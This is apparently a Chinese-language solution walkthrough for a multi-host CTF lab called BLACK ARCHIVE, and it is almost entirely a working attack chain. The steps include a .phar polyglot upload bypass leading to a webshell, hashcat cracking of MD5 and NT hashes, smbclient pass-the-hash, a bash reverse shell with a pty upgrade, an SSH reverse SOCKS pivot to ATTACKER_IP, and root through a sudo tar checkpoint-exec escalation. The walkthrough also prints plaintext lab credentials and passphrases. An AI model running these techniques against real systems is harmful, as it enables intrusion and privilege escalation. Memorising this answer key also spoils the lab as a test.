# BLACK ARCHIVE — Walkthrough（操作記錄）

## FRONTIER (172.20.1.10 / host:8080,8025)

### 1. 全端口掃描
- 發現：`nmap -sC -sV -p- TARGET` → 只有 8080/tcp http、8025/tcp http 兩個 port，沒有其他東西——relay、archive 都沒有映射任何 host port，這次掃描完全看不到
- 測試：直接瀏覽 `http://TARGET:8080/`
- 成功：ROSTER Terminal 首頁，側欄有 Home / Notices / Dependent Status Index / Support Tickets / Building Services / Network Diagnostics（**沒有 Upload**——上傳頁這一輪從側欄拿掉了，要自己掃出來，見 3.）
- 下一步：用委託信裡的三個名字查 Dependent Status Index

### 2. 搜尋三個名字
- 發現：`?page=search&q=` 有真的後端資料，不是裝飾頁
- 測試：`curl "TARGET:8080/?page=search&q=Okafor"`（Wren、Farrow 同法）
- 成功：三筆都回傳真案件卡（case_ref、colony、status），**且都多一個其他案件沒有的欄位：`Internal transfer ref: SPINDLE-7-0119`（Wren/Farrow 類推）**；另外多搜幾個名字會發現 25 筆裡有 22 筆是正常對照組，完全沒有這個欄位
- 下一步：這個欄位自己就是異常，先去翻 Support Tickets 找脈絡，順便查這個功能能不能拿到原始 intake 資料（→ Upload）

### 3. 列舉：目錄列表關了，上傳頁藏起來了
- 發現：`/notes/` 跟 `/uploads/` 的 autoindex 都關掉了，直接開回 **403**；但檔案按名字還是取得到（`/notes/accounts.txt` → 200）。側欄也沒有 Upload，不過 `?page=upload` 路由還在
- 測試：`curl -s -o /dev/null -w '%{http_code}' TARGET:8080/notes/`（→403）；`ffuf -w common.txt -u 'TARGET:8080/?page=FUZZ' -fs <baseline>`
- 成功：ffuf 掃出隱藏的 `upload`；`/notes/` 底下按名字拿得到 `accounts.txt`（輪替狀態，原 `credential_rotation_status.txt` 改名）、`todo.txt`、`welcome.txt`
- 下一步：讀這幾份 notes，再去打 upload 頁

### 4. 讀 notes：密碼不在裡面
- 發現：`accounts.txt` 說 `sysadmin` 從沒 first-login 輪替、還在用登入卡上的範本預設值（devuser 已輪替、deploy 已停用，死線索），但**不寫密碼值**；`welcome.txt` 只說預設值是「帳號開給哪個單位，再接一個抽出來的號碼」；`todo.txt` 只說「有些已結案案件還留著 transfer reference，可能是批次匯入假影」，不說是哪幾筆，也不說只有那幾筆，要靠 2. 的搜尋結果自己對
- 測試：讀完三份——得到「要找的帳號是 `sysadmin`、密碼印在服務台的登入卡上」，但沒有任何一份給出明文
- 成功：確認密碼不是從文件直接讀到的，要靠後面拿到 webmail 原始碼裡的 hash 來破（見 6.）
- 下一步：先打 upload 頁拿 shell

### 5. Upload（只有 `.phar` 繞得過；拿 shell + 故事事實 + 原始碼）
- 發現：`?page=upload` 有副檔名黑名單（`php/php3/php4/php5/php7/php8/phps/pht/phtml/shtml/cgi/pl/py/sh/htaccess` 全擋），`getimagesize()` 檢查還在；頁面文字明講這是案件結案後唯一還能補件的管道
- 測試：純 `.php`（擋）、各種變形（`.phtml`/`.pht`/`.php8`/`.phtm`/`.inc`/`.php.jpg` 全擋）；最後用 GIF89a 檔頭 + PHP payload 的 polyglot 存成 **`.phar`**——黑名單漏了它，而 nginx handler `\.(php|phtml|phar)$` 會交給 php-fpm 執行
- 成功：`GET /uploads/shell.phar?c=id` 回傳 `uid=33(www-data)`
- 下一步：用這個 shell 讀兩樣東西——(a) `/var/backups/roster/reyes_scratch.txt`（不在 webroot、LFI 的 `basename()` 碰不到，只有 RCE 讀得到；T. Reyes 的私人筆記，只有三筆編號跟三次一樣的回答；是否只有這 3 筆有 transfer_ref，要自己搜尋驗證）；(b) `cat /opt/webmail/webmail.py`，拿裡面存的密碼 hash

### 6. 破 webmail 密碼 + 登入 + 收件匣
- 發現：`webmail.py` 的 `USERS` 這一輪不存明文、改存**無鹽 MD5**：`sysadmin` = `5c7da212ccd2405e03e3857b5223e504`（`devuser` 的 digest 是死線索，已輪替）；登入檢查是 `md5(pw)==digest`
- 測試：先用瀏覽器推出格式：登入卡的格式：工單 SUP-3266 裡一張 Records 的卡印著 `B4-4120-` 加八個數字，對照通訊錄（Records 在 Building 4，分機 4120）就知道是「大樓-分機-八位隨機數字」。`todo.txt` 說 `sysadmin` 是開給服務台共用的帳號、還在用當初那張卡；服務台在 Building 2，分機 4301。所以密碼是 `B2-4301-` 加八個數字；再 `hashcat -m 0 -a 3 h.txt 'B2-4301-?d?d?d?d?d?d?d?d'`→ `5c7da212ccd2405e03e3857b5223e504:B2-4301-70122611`；再 `curl -c cookie.txt -X POST TARGET:8025/login --data "user=sysadmin&pass=B2-4301-70122611"`，帶 cookie GET `/inbox`（`/inbox` 沒有效 cookie 一律 302，沒有 `/debug` 或裸讀信箱的捷徑；閒置 20 分鐘 cookie 失效，要重新登入）
- 成功：`sysadmin/B2-4301-70122611` 登入成功（**這組只開 webmail，各主機密碼不再重用**）；33 封信裡挑出關鍵的幾封：**"LEDGER Terminal Access"（SYS-4419）給 RELAY 的值班 SSH `sysadmin/Ldgr-Duty#4471`**（同一封信先丟一個死線索 `svc-relay/R3lay!Access9`）、`root/S3cretDB!2024`（LEDGER sandbox DB）、多部門引言串提到 N. Okafor 跟 transfer_ref 異常、兩封殖民地行政單位問 Okafor（OCPA-R4-11902）跟 Wren（OCPA-R4-11944）案子被 Records 用幾乎同一套話打發、還提到「不是第一次問了」
- 下一步：【推理節點 0，非必經但建立懷疑】把這幾封信跟 `welcome.txt`/`todo.txt`/"New Case Handler Onboarding"/"you're not going to believe this" 的「這只是遷移假影」說法放在一起看——同一種說法出現在太多互不相關的地方，其中「已知的遷移假影」連字句都一樣、剛好黏著 LONGSHORE 名單裡至少兩個名字、黏了好幾年，這時候還沒有鐵證，但應該已經不信官方說法。拿 `Ldgr-Duty#4471` 往 RELAY pivot，但 RELAY 沒映射 SSH port，得先在 FRONTIER 把 webshell 升級成互動式 shell（見 7.）

---

## RELAY (dmz:172.20.1.12 / internal:10.10.0.12 / 無 host port)

### 7. Pivot 進 RELAY（不再能從攻擊機直接 SSH）
- 發現：`nmap -p- TARGET` 只看得到 frontier 的兩個 port，relay 沒有映射任何 port 出來——但它跟 frontier 在同一個 dmz 網段（172.20.1.0/24），container 間互通
- 測試：先用 5. 的 webshell 開一個 bash reverse shell 回自己的 nc listener，再用 `python3 -c 'import pty; pty.spawn("/bin/bash")'` 升級成真正的互動式 TTY（否則 ssh 密碼提示打不進去），然後在這個真終端機裡打 `ssh sysadmin@172.20.1.12`，密碼 `Ldgr-Duty#4471`（webmail SYS-4419 那封信給的，**不是** webmail 的 B2-4301-70122611——各主機一組）
- 成功：拿到 RELAY 上 sysadmin 的 shell
- 下一步：這台是 dual-homed，掃內部服務（`3000` API、`3306` MariaDB）

### 8. LEDGER API
- 發現：`127.0.0.1:3000` 沒對外開 port，但這是在 relay 自己的 shell 裡打，本機服務直接 `127.0.0.1` 就能連
- 測試：`curl 127.0.0.1:3000/api/cases`（只回摘要：id/name/colony）、`/api/cases/1~5`（完整紀錄）、`/api/health`
- 成功：`/api/cases` 列表本身看不到 `transfer_ref`，要逐一查 id 才看得到；`/api/cases/1~3` 完整紀錄有不該存在的 `transfer_ref`；`/api/cases/5` 是服務帳號 `ledger-cairn-sync`（不是案件，第一次看到 CAIRN 這個名字）；`/api/health` 只回報 `archive_fileshare: "degraded"`，不給實際位址
- 下一步：有個叫 CAIRN 的東西存在、而且目前狀態異常，去找它實際的位址跟帳密

### 9. MariaDB（要調參數才連得上）
- 發現：預設 client 遠端連線會被要求 TLS（`ERROR 2026 ... SSL is required`）；另外不要省略 `-h`，也不要用 `localhost` 或 `127.0.0.1`
- 測試：`mariadb -h relay.internal -u root -p'S3cretDB!2024' --skip-ssl ledger`（要寫 `relay.internal` 或這台的 IP；`localhost`、`127.0.0.1` 會被當成 `root@localhost`，得到 `ERROR 1698 Access denied`）
- 成功：加 `--skip-ssl` 之後連上，`SELECT * FROM service_accounts` 拿到：CAIRN Fileshare / sysadmin / cairn.internal——密碼欄是 **NT hash** `094a00b344f30bd97254e4626887f893`（不是明文，備註寫「crack 它，或 pass-the-hash」）；Gateway Maintenance SSH / backup / `bkp_9Vq2-Lr7Tz`（明文，次要路徑，已不是 backup/backup）；三筆死線索。另有 `dependent_case_index`（28 筆背景資料）、`system_migration_log`（第一次點名 ONI Section III / Cmdr. Petrov）、`correspondence_register`（家屬來信登記，optional）
- 下一步：破 CAIRN Fileshare 的 NT hash（`hashcat -m 1000 rockyou` → `microfilm`）或留著 pass-the-hash；`service_accounts` 沒有 CAIRN Records Terminal 的帳密，去查檔案系統

### 10. sync.conf
- 發現：`/etc/ledger/` 目錄下除了 `sync.conf` 還有 `audit_note.txt`
- 測試：`cat /etc/ledger/sync.conf`
- 成功：拿到 `administrator / Records!Access99`（CAIRN Records Terminal 帳密）
- 下一步：pivot 進 CAIRN（cairn.internal，只能從這台內部網段抵達）

---

## ARCHIVE (internal:10.10.0.15 / cairn.internal，無 host port)

### 11. Pivot
- 發現：archive 沒有映射任何 port 到宿主機，而且只在 internal network 上——frontier 碰不到它，只有 relay 是 dual-homed；但 relay 本身沒裝 `smbclient`，SMB 這些工具還是要用攻擊機自己的
- 測試：在 7. 拿到的 relay shell 裡開一個反向 dynamic SOCKS 轉發回攻擊機自己的 sshd：`ssh -R 1080 <自己的帳號>@ATTACKER_IP -N`
- 成功：攻擊機本機 `127.0.0.1:1080` 變成一個 SOCKS 代理，背後走 relay 的網路視角，能碰到 archive
- 下一步：接下來攻擊機自己的工具都用 `proxychains4` 包著打（設定檔指向 `socks5 127.0.0.1 1080`），先掃 SMB

### 12. SMB 列分享
- 發現：密碼用 9. 破出來的 `microfilm`（或直接 pass-the-hash），不是 webmail/SSH 那兩組
- 測試：`proxychains4 smbclient -L //cairn.internal/ -U sysadmin%microfilm`；不破密碼就 `-U 'sysadmin%094a00b344f30bd97254e4626887f893' --pw-nt-hash`
- 成功：列出 `public / confidential / backups` 三個分享。不要加 `-m NT1`，新版 smbclient 會報 `NT_STATUS_INVALID_PARAMETER_MIX`；伺服器收 SMBv1 到 SMB3，預設參數就能連
- 下一步：三個分享都掃一遍

### 13. public（guest 可讀寫）
- 發現：不需要密碼
- 測試：`proxychains4 smbclient //cairn.internal/public -U guest% -c "ls"`
- 成功：拿到 `records_retention_schedule.txt`（解釋 2547 年為什麼一堆舊案被翻出來）、其餘是填充
- 下一步：查 confidential（要密碼）

### 14. confidential
- 發現：`valid users = sysadmin`
- 測試：`proxychains4 smbclient //cairn.internal/confidential -U sysadmin%microfilm -c "ls"`
- 成功：拿到 acquisition directive（SPARTAN-II 名稱正式出現，只講「為什麼帶走、怎麼掩蓋」，不講「後來怎麼了」）、disposition order 掃描件、`cairn_access_log_extract.txt`（Petrov 在 2547-02-11 對 07-B 做過一次 `CUSTODY_STATUS_SET`）、`spartan_designation_crosscheck.txt`（兩筆 case_ref 對現役 Spartan 編號的比對，完全沒有姓名）、`descriptions_on_file_11944.txt`（不同年代對同一個孩子的描述，optional）、**`cairn_backup_key`（真的 SSH 私鑰，有通行碼）**、`legacy_service_credentials.txt`（寫明通行碼登記在 07-B 的保管紀錄裡）
- 下一步：這台的 SSH 密碼認證被關掉了，要用這把 key；通行碼要等 19. 調閱 106

### 15. SSH（key-only，做完 19. 才進得去）
- 發現：連 SMB 的 `microfilm` 對這台 SSH 也完全無效（`PasswordAuthentication no`，`Permission denied (publickey)`）——一定要用 key
- 測試：`chmod 600 cairn_backup_key; proxychains4 ssh -i cairn_backup_key sysadmin@cairn.internal`（走同一條 SOCKS 隧道，不用另開 jump host）
- 失敗：要求通行碼，`microfilm`、`Records!Access99` 都不對
- 成功（19. 之後）：通行碼 `VLT-7730-quarry-ember-52`，拿到 archive 本機 shell

### 16. backups（guest 可讀寫）
- 測試：`proxychains4 smbclient //cairn.internal/backups -U guest% -c "ls"`
- 成功：拿到 `casualty_log_partial.txt`（四筆 augmentation 結果，**只有 case_ref，沒有姓名也沒有 Spartan 編號**）、`training_roster_fragment.txt`（只有代號+殖民地+年齡）、`foia_review_2553.txt`（N. Okafor 2553 年正規申請被駁回，內部備註她的名字跟遷移事務員同名）、`n.okafor_badge_photo.jpg`、`correspondence_11887_transcripts.txt`、`property_room_cabinet2_count.txt`、`print_2-12_reverse.jpg`（家屬信件與個人物品，optional）
- 下一步：訓練代號要自己還原成真名（見推理節點）；`casualty_log_partial.txt` 也要靠自己的對照表還原，見 17.

### 17. 案件結果 + Spartan 編號重建（跨分享比對，不需要新指令，靠自己的筆記）
- 發現：`casualty_log_partial.txt`（16.，backups share，guest 權限）跟 `spartan_designation_crosscheck.txt`（14.，confidential share，要 sysadmin 密碼）**都只用 case_ref，完全不寫姓名**，而且分別放在存取權限不同的兩個分享區，不是同一份文件的兩個部分
- 測試：沒有新指令要打——把手上已經有的三樣東西攤開對表：(a) Act I/II 就記下的 case_ref↔姓名對照（`OCPA-R4-11902=Okafor`、`11944=Wren`、`11887=Farrow`、`10733=Voight`）、(b) 16. 的結果表（`11902` 死亡、`11944` 現役、`11887` 除役有爭議、`10733` 現役）、(c) 14. 的編號表（`11944=Spartan-108`、`10733=Spartan-128`）
- 成功：拼出「Talia Wren 現役、編號 Spartan-108」「Samuel Voight 現役、編號 Spartan-128」——這個結論沒有任何一份文件單獨講過，是三份文件對表出來的
- 下一步：CAIRN Records Terminal 還沒登入，去登入讀六份文件

### 18. CAIRN Records Terminal 登入
- 發現：`/dashboard`、`/records/*` 要 session cookie
- 測試：`proxychains4 curl -c cairn_cookies.txt -X POST cairn.internal:8080/login -d "username=administrator&password=Records!Access99"`（帳密是 10. 在 `sync.conf` 找到的合法帳密，不是 14.；`-c cairn_cookies.txt` 存下這台自己的 session cookie，不要沿用 6. webmail 那份 `cookie.txt`——是兩台不同主機、各自獨立的 session）
- 成功：302 + `Set-Cookie: cairn_session=...`，存進 `cairn_cookies.txt`
- 下一步：帶著這個 cookie 讀 dashboard

### 19. 讀六份 CAIRN 文件（101-106；107-111 是庫房雜務，跟劇情無關）
- 測試：`proxychains4 curl -b cairn_cookies.txt cairn.internal:8080/dashboard`，再逐一 `proxychains4 curl -b cairn_cookies.txt .../records/101~105`；106 封存，先用 16. 的訓練名冊、104 與 105 推出 07-B 是 Farrow，再 `POST .../records/106`，`case_number=OCPA-R4-11887`
- 成功：101 Disposition Order、102 替代協議規格表（不寫明用途，要自己推）＋ Castel 手寫「簽了其中三份」（**沒寫是哪三份**——她是 ONI 端醫療督導，不是到場簽署的人）、103 Halsey 書信、104 Kade 備忘錄（追加「07-B」線索）、105 Medical Cert Log（102 只說三份、沒寫哪三份，這裡列出四筆並分「當地簽署醫師」跟「ONI 檔案審核」兩欄，要自己數才知道第四份的 ONI 端審核是 Achebe 而非 Castel）、106 07-B 低溫轉移授權（附條有金鑰通行碼 `VLT-7730-quarry-ember-52`）
- 下一步：四個推理節點——(0) 17. 已經做過的案件結果/編號重建；(1) 102 說三份、沒寫哪三份 vs 105 列出四筆，要自己數出少了哪一筆、誰簽的；(2) 用 16. 的訓練名冊把 07-B 代號還原成 Farrow（名冊是片段，要用 105 的批次統計「Skopje 1」排除第二人），發現 Kade 說的跟官方紀錄矛盾；(3) 106 給出第三個互相矛盾的版本，遊戲不解答哪個真——都做完之後去提權

### 20. 本機提權（sudo tar 萬用字元 + GTFOBins）
- 發現：沒有 cron / PATH hijack / world-writable 腳本。`sudo -l` 顯示一條規則：`(root) NOPASSWD: /usr/bin/tar -czf /var/backups/cairn/records-*.tgz /srv/share/*`——binary/flag/路徑都釘死，但用了 sudoers 的 `*`，而 `*` 連空白都匹配，所以能在後面再掛額外的 tar 選項
- 測試：`cd /srv/share`，`sudo /usr/bin/tar -czf /var/backups/cairn/records-x.tgz /srv/share/public --checkpoint=1 --checkpoint-action=exec=/tmp/x.sh`（`x.sh` 內容 `cp /bin/bash /tmp/rootbash; chmod 4755 /tmp/rootbash`，GTFOBins「tar」條目）
- 成功：`/tmp/rootbash -p` → `euid=0(root)`
- 下一步：讀最終文件

### 21. 最終文件
- 測試：`cat /root/cairn_disposition_review.txt`
- 成功：讀到一張未完成的保管狀態審查表，不附解釋。要對照保存排程、存取紀錄與 101，自己推出「審查為何開立、誰跳過、有沒有授權、為什麼」（推論見 `solution.md` 第 14 節）；07-B 的三份矛盾來源依然沒有標準答案
- 下一步：（無，案件結束——但完整真相見 `truth-zh.md` / `truth-en.md`）
